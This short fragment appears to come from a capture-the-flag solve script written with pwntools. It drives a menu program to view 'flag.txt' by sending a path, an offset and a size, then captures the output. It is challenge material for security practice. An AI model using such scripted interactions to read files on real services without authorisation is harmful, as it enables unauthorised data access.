p.recvuntil(b'> ')
p.sendline(b'1')                # View a file
p.recvuntil(b'Path: ');  p.sendline(b'flag.txt')
p.recvuntil(b'Offset: '); p.sendline(b'0')
p.recvuntil(b'Size: ');  p.sendline(b'200')
out = p.recvuntil(b'--- end ---')
